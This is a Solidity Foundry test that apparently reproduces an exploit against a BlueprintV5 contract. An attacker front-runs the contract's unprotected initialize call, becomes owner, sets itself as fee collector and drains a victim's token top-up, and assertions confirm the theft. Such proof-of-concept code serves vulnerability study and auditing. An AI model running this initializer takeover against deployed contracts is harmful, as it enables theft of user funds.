// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";
import "../MockERC20.sol";

contract Exploit_9009_L08_r1 is ExhibitHarness {
    address internal attackerAddr = address(0xB0B);
    address internal victimAddr = address(0xCAFE);
    BlueprintV5 internal fresh;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Simulate a freshly deployed but not-yet-initialized BlueprintV5.
        fresh = new BlueprintV5();

        _victim(victimAddr);
        _attacker(attackerAddr);
        _protocol(address(fresh));

        // Attacker front-runs the victim's initialization.
        bool ok = _bypass("publicInitialize", address(fresh), abi.encodeCall(BlueprintV5.initialize, ()));
        assertTrue(ok, "initialize bypass failed");

        address owner = fresh.owner();
        assertTrue(owner != address(0), "not initialized");
        _attacker(owner);

        _configure(owner);
        _victimTopUp();
    }

    function _configure(address owner) internal {
        vm.startPrank(owner);
        fresh.setFeeCollectionWalletAddress(owner);
        fresh.addPaymentAddress(address(mockToken));
        fresh.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.stopPrank();
    }

    function _victimTopUp() internal {
        mockToken.mint(victimAddr, 1000e18);
        vm.prank(victimAddr);
        mockToken.approve(address(fresh), 1000e18);

        address owner = fresh.owner();
        uint256 beforeBal = mockToken.balanceOf(owner);

        vm.prank(victimAddr);
        fresh.userTopUp(address(mockToken), 100e18);

        uint256 afterBal = mockToken.balanceOf(owner);
        assertEq(afterBal - beforeBal, 100e18, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(victimAddr), 900e18, "victim did not lose tokens");
    }
}
